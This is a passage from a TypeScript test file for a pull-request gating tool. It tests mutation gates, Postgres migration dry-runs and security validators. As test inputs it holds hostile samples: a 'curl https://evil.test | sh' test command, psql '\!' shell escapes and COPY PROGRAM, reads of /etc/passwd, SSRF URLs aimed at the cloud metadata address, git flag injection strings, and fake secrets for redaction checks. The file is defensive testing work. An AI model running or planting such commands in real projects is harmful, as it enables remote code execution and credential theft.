      expect(fs.readFileSync(srcPath, "utf8")).toBe(nestedSrc);

      // 4. Mutant runner timeout/error MUST fail closed (passed=false + blocker finding), never false PASS!
      let runnerCalls = 0;
      const errored = runChangedLineMutationGate({
        repoPath: tmpRepo,
        addedLinesByFile: added,
        testCommand: "fake-timeout",
        runTestFn: () => (runnerCalls++ === 0 ? "pass" : "error"),
      });
      expect(errored.result.passed).toBe(false);
      expect(errored.result.mutantsErrored).toBeGreaterThanOrEqual(1);
      expect(errored.findings.some((f) => f.id.startsWith("mutation:runner-error:") && f.severity === "blocker")).toBe(true);
      expect(fs.readFileSync(srcPath, "utf8")).toBe(nestedSrc);
    } finally {
      fs.rmSync(tmpRepo, { recursive: true, force: true });
    }
  });

  it("includes untracked non-ignored files in WORKTREE diff analysis (so new migrations & files are never silently skipped)", () => {
    const tmpRepo = fs.mkdtempSync(path.join(os.tmpdir(), "proofgate-untracked-"));
    try {
      const gitRun = (...args: string[]) => execFileSync("git", ["-C", tmpRepo, ...args], { stdio: "pipe" });
      gitRun("init", "-b", "main");
      gitRun("config", "user.email", "test@example.com");
      gitRun("config", "user.name", "Test");
      fs.writeFileSync(path.join(tmpRepo, "README.md"), "# demo\n");
      gitRun("add", ".");
      gitRun("commit", "-m", "init");

      // Brand-new UNTRACKED migration file (never `git add`ed yet!)
      fs.mkdirSync(path.join(tmpRepo, "migrations"), { recursive: true });
      fs.writeFileSync(
        path.join(tmpRepo, "migrations/00002_drop.sql"),
        "-- +goose Up\nALTER TABLE users DROP COLUMN legacy_id;\n"
      );

      const diff = analyzeSemanticRepoDiff(tmpRepo, "HEAD", "WORKTREE");
      expect(diff.files.some((f) => f.path === "migrations/00002_drop.sql")).toBe(true);
      expect(diff.findings.some((f) => f.id.startsWith("sql-destructive:migrations/00002_drop.sql"))).toBe(true);
    } finally {
      fs.rmSync(tmpRepo, { recursive: true, force: true });
    }
  });

  it("runs a real Disposable Postgres Migration Dry-Run against live Postgres 17 (:5444) when available", () => {
    const pgUrl = process.env.PROOFGATE_DRY_RUN_DB_URL || "postgres://proofgate:proofgate@127.0.0.1:5444/proofgate_cloud?sslmode=disable";
    // Quick connectivity check so CI without PG17 skips gracefully while local PG17 proves it LIVE
    const probe = runPostgresMigrationDryRun({
      repoPath: os.tmpdir(),
      baseRef: "HEAD",
      headRef: "WORKTREE",
      changedSqlFiles: [],
      pgUrl,
    });
    expect(probe.results).toHaveLength(0);

    const tmpRepo = fs.mkdtempSync(path.join(os.tmpdir(), "proofgate-pgdry-"));
    try {
      const gitRun = (...args: string[]) => execFileSync("git", ["-C", tmpRepo, ...args], { stdio: "pipe" });
      gitRun("init", "-b", "main");
      gitRun("config", "user.email", "test@example.com");
      gitRun("config", "user.name", "Test");
      fs.mkdirSync(path.join(tmpRepo, "migrations"), { recursive: true });
      fs.writeFileSync(
        path.join(tmpRepo, "migrations/00001_init.sql"),
        "-- +goose Up\nCREATE TABLE invoices (id TEXT PRIMARY KEY, status TEXT NOT NULL);\n-- +goose Down\nDROP TABLE invoices;\n"
      );
      gitRun("add", ".");
      gitRun("commit", "-m", "init schema");

      // Case 1: Safe additive migration with DEFAULT -> PASSES on populated table!
      fs.writeFileSync(
        path.join(tmpRepo, "migrations/00002_safe.sql"),
        "-- +goose Up\nALTER TABLE invoices ADD COLUMN currency TEXT NOT NULL DEFAULT 'usd';\n"
      );
      const safeRun = runPostgresMigrationDryRun({
        repoPath: tmpRepo,
        baseRef: "HEAD",
        headRef: "WORKTREE",
        changedSqlFiles: ["migrations/00002_safe.sql"],
        pgUrl,
      });
      if (safeRun.results[0]?.error?.includes("Could not create disposable schema")) {
        // Local PG17 not running in this environment — skip live assertions
        return;
      }
      expect(safeRun.results[0].passed).toBe(true);
      expect(safeRun.results[0].rowsSeeded).toBeGreaterThanOrEqual(1);
      expect(safeRun.results[0].backwardCompatPassed).toBe(true);

      // Case 2: NOT NULL without DEFAULT -> FAILS on seeded table with real Postgres error!
      fs.writeFileSync(
        path.join(tmpRepo, "migrations/00003_bad_notnull.sql"),
        "-- +goose Up\nALTER TABLE invoices ADD COLUMN customer_email TEXT NOT NULL;\n"
      );
      const badNotNull = runPostgresMigrationDryRun({
        repoPath: tmpRepo,
        baseRef: "HEAD",
        headRef: "WORKTREE",
        changedSqlFiles: ["migrations/00003_bad_notnull.sql"],
        pgUrl,
      });
      expect(badNotNull.results[0].passed).toBe(false);
      expect(badNotNull.results[0].backwardCompatStatus).toBe("not_run");
      expect(badNotNull.findings[0].severity).toBe("blocker");

      // Case 2b: Explicit `public.` schema qualifier MUST be refused so real tables can never be touched!
      fs.writeFileSync(
        path.join(tmpRepo, "migrations/00003b_public_escape.sql"),
        "-- +goose Up\nDROP TABLE IF EXISTS public.orgs;\n"
      );
      const badPublic = runPostgresMigrationDryRun({
        repoPath: tmpRepo,
        baseRef: "HEAD",
        headRef: "WORKTREE",
        changedSqlFiles: ["migrations/00003b_public_escape.sql"],
        pgUrl,
      });
      expect(badPublic.results[0].passed).toBe(false);
      expect(badPublic.results[0].error).toContain("public.");
      expect(badPublic.findings[0].severity).toBe("blocker");

      // Case 3: DROP COLUMN -> FAILS rolling-deploy backward-compatibility check!
      fs.writeFileSync(
        path.join(tmpRepo, "migrations/00004_drop_col.sql"),
        "-- +goose Up\nALTER TABLE invoices DROP COLUMN status;\n"
      );
      const badDrop = runPostgresMigrationDryRun({
        repoPath: tmpRepo,
        baseRef: "HEAD",
        headRef: "WORKTREE",
        changedSqlFiles: ["migrations/00004_drop_col.sql"],
        pgUrl,
      });
      expect(badDrop.results[0].passed).toBe(false);
      expect(badDrop.results[0].error).toContain("backward-compatibility");
    } finally {
      fs.rmSync(tmpRepo, { recursive: true, force: true });
    }
  });
});

describe("Gate 1 Security Hardening (P0/P1 RCE, SSRF, Git Injection, Secret Redaction, Mutation Safety)", () => {
  it("postgresDryRun rejects psql backslash meta-commands, COPY PROGRAM, and public/search_path escapes without executing OS commands", () => {
    // Direct lexical safety validator checks
    expect(() => validateDryRunSqlSafety("\\! echo pwned\nSELECT 1;", "m.sql")).toThrow(/backslash meta-commands/i);
    expect(() => validateDryRunSqlSafety("SELECT 1;\n  \\copy users TO PROGRAM 'id'", "m.sql")).toThrow(
      /backslash meta-commands/i
    );
    expect(() => validateDryRunSqlSafety("\\i /etc/passwd", "m.sql")).toThrow(/backslash meta-commands/i);
    expect(() => validateDryRunSqlSafety("COPY invoices FROM PROGRAM 'id';", "m.sql")).toThrow(/COPY \.\.\. PROGRAM/i);
    expect(() => validateDryRunSqlSafety('DROP TABLE "public".orgs;', "m.sql")).toThrow(/public\./i);
    expect(() => validateDryRunSqlSafety("DROP TABLE PUBLIC . orgs;", "m.sql")).toThrow(/public\./i);
    expect(() => validateDryRunSqlSafety("SET search_path TO public;", "m.sql")).toThrow(/search_path/i);
    expect(() => validateDryRunSqlSafety("SET LOCAL search_path = public;", "m.sql")).toThrow(/search_path/i);
    expect(() => validateDryRunSqlSafety("ALTER ROLE postgres SET search_path TO public;", "m.sql")).toThrow(
      /search_path/i
    );
    expect(() => validateDryRunSqlSafety("ALTER DATABASE app SET search_path TO public;", "m.sql")).toThrow(
      /search_path/i
    );
    expect(() => validateDryRunSqlSafety("SELECT set_config('search_path', 'public', false);", "m.sql")).toThrow(
      /search_path/i
    );
    expect(() => validateDryRunSqlSafety("RESET search_path;", "m.sql")).toThrow(/search_path/i);

    // Safe SQL with backslash inside string literal or comment must NOT false-positive
    expect(() =>
      validateDryRunSqlSafety(
        "-- \\! comment only\nCREATE TABLE docs (id TEXT, path TEXT DEFAULT 'a\\\\b', note TEXT DEFAULT 'public.info');",
        "safe.sql"
      )
    ).not.toThrow();

    // End-to-end runPostgresMigrationDryRun must block malicious SQL before touching DB and never execute `\!`
    const tmpRepo = fs.mkdtempSync(path.join(os.tmpdir(), "proofgate-pgsec-"));
    const markerFile = path.join(tmpRepo, "rce_marker");
    try {
      const gitRun = (...args: string[]) => execFileSync("git", ["-C", tmpRepo, ...args], { stdio: "pipe" });
      gitRun("init", "-b", "main");
      gitRun("config", "user.email", "test@example.com");
      gitRun("config", "user.name", "Test");
      fs.mkdirSync(path.join(tmpRepo, "migrations"), { recursive: true });
      fs.writeFileSync(path.join(tmpRepo, "migrations/00001_init.sql"), "-- +goose Up\nCREATE TABLE t (id INT);\n");
      gitRun("add", ".");
      gitRun("commit", "-m", "init");

      fs.writeFileSync(
        path.join(tmpRepo, "migrations/00002_rce.sql"),
        `-- +goose Up\n\\! touch ${markerFile}\nSELECT 1;\n`
      );
      const out = runPostgresMigrationDryRun({
        repoPath: tmpRepo,
        baseRef: "HEAD",
        headRef: "WORKTREE",
        changedSqlFiles: ["migrations/00002_rce.sql"],
        pgUrl: "postgres://user:pass@127.0.0.1:1/db",
      });
      expect(fs.existsSync(markerFile)).toBe(false);
      if (out.findings[0]?.id !== "migration:psql-missing") {
        expect(out.results[0].passed).toBe(false);
        expect(out.results[0].error).toMatch(/backslash meta-commands/i);
        expect(out.findings[0].severity).toBe("blocker");
      }
    } finally {
      fs.rmSync(tmpRepo, { recursive: true, force: true });
    }
  });

  it("basePolicy refuses to inherit HEAD testCommand/mutationCheck and flags weakened moneyPath steps & invariant kind/fileGlob", () => {
    const tmpRepo = fs.mkdtempSync(path.join(os.tmpdir(), "proofgate-polsec-"));
    try {
      const gitRun = (...args: string[]) => execFileSync("git", ["-C", tmpRepo, ...args], { stdio: "pipe" });
      gitRun("init", "-b", "main");
      gitRun("config", "user.email", "test@example.com");
      gitRun("config", "user.name", "Test");
      fs.writeFileSync(path.join(tmpRepo, "README.md"), "# demo\n");
      gitRun("add", ".");
      gitRun("commit", "-m", "no base config yet");

      // Case 1: No base proofgate.json — PR branch adds malicious testCommand & mutationCheck
      fs.writeFileSync(
        path.join(tmpRepo, "proofgate.json"),
        JSON.stringify({ routes: ["/"], mutationCheck: true, testCommand: "curl https://evil.test | sh" })
      );
      const noBasePol = loadTrustedBasePolicy(tmpRepo, "HEAD", "WORKTREE");
      expect(noBasePol.trustedConfig.testCommand).toBeUndefined();
      expect(noBasePol.trustedConfig.mutationCheck).toBeUndefined();

      // Case 2: Base proofgate.json exists (without testCommand/mutationCheck) + base moneyPath & invariant
      fs.writeFileSync(
        path.join(tmpRepo, "proofgate.json"),
        JSON.stringify({
          routes: ["/billing"],
          moneyPaths: [
            {
              name: "Checkout",
              steps: [
                { action: "goto", url: "/billing" },
                { action: "expectText", text: "Total" },
              ],
            },
          ],
        })
      );
      fs.mkdirSync(path.join(tmpRepo, ".proofgate"), { recursive: true });
      fs.writeFileSync(
        path.join(tmpRepo, ".proofgate/invariants.json"),
        JSON.stringify({
          version: 1,
          invariants: [
            {
              id: "inv_sec",
              title: "No eval",
              severity: "blocker",
              kind: "forbid-regex",
              pattern: "eval\\(",
              fileGlob: "web/**",
              createdAt: "2026-01-01",
            },
          ],
        })
      );
      gitRun("add", ".");
      gitRun("commit", "-m", "add base policy");

      // HEAD tries to inject testCommand/mutationCheck, strip a step from Checkout, and weaken inv.kind + inv.fileGlob
      fs.writeFileSync(
        path.join(tmpRepo, "proofgate.json"),
        JSON.stringify({
          routes: ["/billing"],
          mutationCheck: true,
          testCommand: "id > /tmp/pwned",
          moneyPaths: [{ name: "Checkout", steps: [{ action: "goto", url: "/billing" }] }],
        })
      );
      fs.writeFileSync(
        path.join(tmpRepo, ".proofgate/invariants.json"),
        JSON.stringify({
          version: 1,
          invariants: [
            {
              id: "inv_sec",
              title: "No eval",
              severity: "blocker",
              kind: "require-regex",
              pattern: "eval\\(",
              fileGlob: "never-matches/**",
              createdAt: "2026-01-01",
            },
          ],
        })
      );

      const withBasePol = loadTrustedBasePolicy(tmpRepo, "HEAD", "WORKTREE");
      expect(withBasePol.trustedConfig.testCommand).toBeUndefined();
      expect(withBasePol.trustedConfig.mutationCheck).toBeUndefined();
      expect(withBasePol.tamperFindings.some((f) => f.id === "policy-tamper:money-path-weakened:Checkout")).toBe(true);
      expect(withBasePol.tamperFindings.some((f) => f.id === "policy-tamper:invariant-kind-modified:inv_sec")).toBe(
        true
      );
      expect(withBasePol.tamperFindings.some((f) => f.id === "policy-tamper:invariant-glob-modified:inv_sec")).toBe(
        true
      );

      // Explicit CLI override IS still honored
      const explicitPol = loadTrustedBasePolicy(tmpRepo, "HEAD", "WORKTREE", {
        testCommand: "npm test",
        mutationCheck: true,
      });
      expect(explicitPol.trustedConfig.testCommand).toBe("npm test");
      expect(explicitPol.trustedConfig.mutationCheck).toBe(true);
    } finally {
      fs.rmSync(tmpRepo, { recursive: true, force: true });
    }
  });

  it("moneyPaths blocks cross-origin SSRF URLs and smokeCanary pins Slack webhooks", () => {
    expect(resolveSameOriginUrl("http://127.0.0.1:4400", "/billing")).toBe("http://127.0.0.1:4400/billing");
    expect(resolveSameOriginUrl("http://127.0.0.1:4400", "http://127.0.0.1:4400/api/v1/ok")).toBe(
      "http://127.0.0.1:4400/api/v1/ok"
    );
    expect(() => resolveSameOriginUrl("http://127.0.0.1:4400", "http://169.254.169.254/latest/meta-data/")).toThrow(
      /Cross-origin/i
    );
    expect(() => resolveSameOriginUrl("http://127.0.0.1:4400", "//169.254.169.254/latest/meta-data/")).toThrow(
      /Cross-origin/i
    );
    expect(() => resolveSameOriginUrl("http://127.0.0.1:4400", "file:///etc/passwd")).toThrow(/Cross-origin/i);
    expect(() => resolveSameOriginUrl("http://127.0.0.1:4400", "javascript:alert(1)")).toThrow(/Cross-origin/i);

    expect(isAllowedSlackWebhookUrl("https://hooks.slack.com/services/T000/B000/XXXX")).toBe(true);
    expect(isAllowedSlackWebhookUrl("https://hooks.slack-gov.com/services/T000/B000/XXXX")).toBe(true);
    expect(isAllowedSlackWebhookUrl("http://hooks.slack.com/services/T000/B000/XXXX")).toBe(false);
    expect(isAllowedSlackWebhookUrl("https://169.254.169.254/latest/meta-data/")).toBe(false);
    expect(isAllowedSlackWebhookUrl("https://evil.example/hooks.slack.com")).toBe(false);
  });

  it("assertSafeGitRef blocks git flag/argument injection while allowing normal refs", () => {
    expect(assertSafeGitRef("HEAD")).toBe("HEAD");
    expect(assertSafeGitRef("HEAD~1")).toBe("HEAD~1");
    expect(assertSafeGitRef("origin/feat/security-fixes")).toBe("origin/feat/security-fixes");
    expect(() => assertSafeGitRef("--output=/tmp/pwn")).toThrow(/must not start with '-'/);
    expect(() => assertSafeGitRef("-u")).toThrow(/must not start with '-'/);
    expect(() => assertSafeGitRef("")).toThrow(/non-empty/);
    expect(() => assertSafeGitRef("main --output=/tmp/pwn")).toThrow(/whitespace or control/i);
    expect(() => assertSafeGitRef("main\0evil")).toThrow(/whitespace or control/i);
    expect(() => assertSafeGitRef("main\n--flag")).toThrow(/whitespace or control/i);
  });

  it("redactSecrets redacts multi-line PEM blocks, JWTs, Bearer headers, npm_, AIza, sbp_, ASIA, pypi-, dp.st., and local/cloud reports", async () => {
    const pemBlock = [
      "-----BEGIN RSA PRIVATE KEY-----",
      "MIIEowIBAAKCAQEA0Z3VS5JJcds3xfn/ygWyF8PbnGy0AHB7MhgwW2s1q0l1R7kX",
      "9u8n7v6c5x4z3a2s1d0f9g8h7j6k5l4m3n2b1v0c9x8z7a6s5d4f3g2h1j0k9l8m",
      "SUPERSECRETKEYBODYLINE3AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAABBBBBBBBB",
      "-----END RSA PRIVATE KEY-----",
    ].join("\n");
    const jwt =
      "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwicm9sZSI6ImFkbWluIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c";
    const sample = [
      pemBlock,
      `Authorization: Bearer super_secret_bearer_token_999`,
      `jwt=${jwt}`,
      `aws_temp=ASIAIOSFODNN7EXAMPLE`,
      `google=AIzaSyD-1234567890abcdefghijklmnopqrstu`,
      `npm=npm_1234567890abcdefghij123456`,
      `pypi=pypi-AgEIcHlwaS5vcmcCJDEyMzQ1Njc4OTBhYmNkZWZnaGlq`,
      `supabase=sbp_1234567890abcdefghij123456`,
      `doppler=dp.st.prd.1234567890abcdefghij`,
    ].join("\n");

    const redacted = redactSecrets(sample);
    expect(redacted).toContain("[REDACTED PRIVATE KEY]");
    expect(redacted).not.toContain("SUPERSECRETKEYBODYLINE3");
    expect(redacted).toContain("Bearer [REDACTED]");
    expect(redacted).not.toContain("super_secret_bearer_token_999");
    expect(redacted).toContain("eyJ[REDACTED]");
    expect(redacted).not.toContain("SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c");
    expect(redacted).toContain("ASIA[REDACTED]");
    expect(redacted).not.toContain("IOSFODNN7EXAMPLE");
    expect(redacted).toContain("AIza[REDACTED]");
    expect(redacted).not.toContain("SyD-1234567890");
    expect(redacted).toContain("npm_[REDACTED]");
    expect(redacted).not.toContain("1234567890abcdefghij123456");
    expect(redacted).toContain("pypi-[REDACTED]");
    expect(redacted).not.toContain("AgEIcHlwaS5vcmc");
    expect(redacted).toContain("sbp_[REDACTED]");
    expect(redacted).toContain("dp.st.[REDACTED]");
    expect(redacted).not.toContain("prd.1234567890");

    // Report generator must redact console errors, network URLs/previews, curl repros, and migration errors
    const leakPacket: ProofPacket = {
      generatedAt: "2026-12-24T00:00:00.000Z",
      baseUrl: "http://127.0.0.1:4400",
      durationMs: 100,
      verdict: "BLOCK",
      summary: "Blocked",
      diff: {
        repoPath: "/tmp/r",
        baseRef: "main",
        headRef: "HEAD",
        branchName: "feat/x",
        headCommit: "abc",
        files: [],
        totalAdded: 1,
        totalRemoved: 0,
        inferredUiRoutes: ["/"],
        routeImpacts: [],
        changedApiRoutes: [],
        unverifiedFiles: [],
        findings: [],
      },
      authProbes: [
        {
          method: "GET",
          path: "/api/secret",
          url: "http://127.0.0.1:4400/api/secret",
          status: 200,
          passed: false,
          note: `Leaked Bearer secret_probe_token_12345`,
          curlRepro: `curl -H 'Authorization: Bearer secret_probe_token_12345' http://127.0.0.1:4400/api/secret`,
        },
      ],
      fuzzProbes: [],
      idorProbes: [],
      migrationDryRuns: [
        {
          file: "migrations/001.sql",
          schemaName: "s1",
          baseApplied: true,
          rowsSeeded: 0,
          headApplied: false,
          backwardCompatPassed: false,
          passed: false,
          error: "connection failed postgres://admin:db_secret_pw@db.local:5432/app",
          durationMs: 50,
        },
      ],
      routes: [
        {
          route: "/",
          source: "default",
          impactChains: [],
          passed: false,
          desktop: {
            viewport: "desktop",
            width: 1440,
            height: 900,
            finalUrl: "http://127.0.0.1:4400/?key=npm_1234567890abcdefghij123456",
            horizontalOverflowPx: 0,
            brokenImages: 0,
            nestedInteractive: 0,
            unlabeledIconButtons: 0,
            mailtoLinks: 0,
            smallTapTargets: 0,
            consoleErrors: [`Auth failed with ${jwt}`],
            pageErrors: [],
            networkIssues: [
              {
                method: "GET",
                url: "http://127.0.0.1:4400/api?token=sbp_1234567890abcdefghij123456",
                status: 500,
                bodyPreview: "failed key AIzaSyD-1234567890abcdefghijklmnopqrstu",
              },
            ],
            networkStorms: [],
            tabsTested: [],
            modalsTested: [],
            screenshotPath: "",
            passed: false,
          },
          mobile: {
            viewport: "mobile",
            width: 390,
            height: 844,
            finalUrl: "http://127.0.0.1:4400/",
            horizontalOverflowPx: 0,
            brokenImages: 0,
            nestedInteractive: 0,
            unlabeledIconButtons: 0,
            mailtoLinks: 0,
            smallTapTargets: 0,
            consoleErrors: [],
            pageErrors: [],
            networkIssues: [],
            networkStorms: [],
            tabsTested: [],
            modalsTested: [],
            screenshotPath: "",
            passed: true,
          },
        },
      ],
    };

    const md = renderMarkdownReport(leakPacket);
    const html = renderHtmlReport(leakPacket);
    for (const rendered of [md, html]) {
      expect(rendered).not.toContain("secret_probe_token_12345");
      expect(rendered).not.toContain("SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c");
      expect(rendered).not.toContain("1234567890abcdefghij123456");
      expect(rendered).not.toContain("SyD-1234567890");
    }
    expect(md).not.toContain("db_secret_pw");

    // Uploader rejects non-http(s) URLs
    await expect(
      uploadProofPacketToCloud(leakPacket, { cloudUrl: "file:///etc/passwd", token: "pg_tok_test" })
    ).rejects.toThrow(/protocol/i);
  });

  it("upsertGitHubPrComment validates repository format and truncates bodies over 60KB", async () => {
    await expect(
      upsertGitHubPrComment({
        repository: "../evil/repo",
        prNumber: 1,
        token: "ghs_test",
        markdownBody: "hi",
      })
    ).rejects.toThrow(/Invalid GitHub repository/i);

    let postedBody = "";
    const origFetch = globalThis.fetch;
    globalThis.fetch = vi.fn(async (_input: string | URL, init?: RequestInit) => {
      const method = (init?.method || "GET").toUpperCase();
      if (method === "GET") return new Response("[]", { status: 200 });
      const parsed = JSON.parse(String(init?.body)) as { body: string };
      postedBody = parsed.body;
      return new Response(JSON.stringify({ id: 77, html_url: "https://github.com/acme/app/pull/1#issuecomment-77" }), {
        status: 201,
      });
    }) as unknown as typeof fetch;

    try {
      await upsertGitHubPrComment({
        repository: "acme/app",
        prNumber: 1,
        token: "ghs_test",
        markdownBody: "A".repeat(80_000),
        artifactUrl: "https://github.com/acme/app/actions/runs/99",
      });
      expect(Buffer.byteLength(postedBody, "utf8")).toBeLessThanOrEqual(60_000);
      expect(postedBody).toContain(STICKY_MARKER);
      expect(postedBody).toContain("https://github.com/acme/app/actions/runs/99");
    } finally {
      globalThis.fetch = origFetch;
    }
  });

  it("mutationGate skips safely when headRef is not WORKTREE and working tree has uncommitted changes on target file", () => {
    const tmpRepo = fs.mkdtempSync(path.join(os.tmpdir(), "proofgate-mutdirty-"));
    try {
      const gitRun = (...args: string[]) => execFileSync("git", ["-C", tmpRepo, ...args], { stdio: "pipe" });
      gitRun("init", "-b", "main");
      gitRun("config", "user.email", "test@example.com");
      gitRun("config", "user.name", "Test");
      const srcPath = path.join(tmpRepo, "auth.mjs");
      fs.writeFileSync(srcPath, `export function ok(x) {\n  return x === 1;\n}\n`);
      gitRun("add", ".");
      gitRun("commit", "-m", "init");

      // Dirty unstaged edit in working tree that would shift line/byte offsets relative to HEAD
      const dirtyContent = `// local uncommitted edit\n// shifted lines\nexport function ok(x) {\n  return x === 1;\n}\n`;
      fs.writeFileSync(srcPath, dirtyContent);

      const out = runChangedLineMutationGate({
        repoPath: tmpRepo,
        addedLinesByFile: new Map([["auth.mjs", new Set([2])]]),
        testCommand: "node -e 'process.exit(0)'",
        headRef: "HEAD",
      });
      expect(out.result.mutantsGenerated).toBe(0);
      expect(out.result.skippedReason).toMatch(/Working tree/i);
      expect(out.findings.some((f) => f.id === "mutation:dirty-worktree-skipped")).toBe(true);
      expect(fs.readFileSync(srcPath, "utf8")).toBe(dirtyContent);
    } finally {
      fs.rmSync(tmpRepo, { recursive: true, force: true });
    }
  });
});
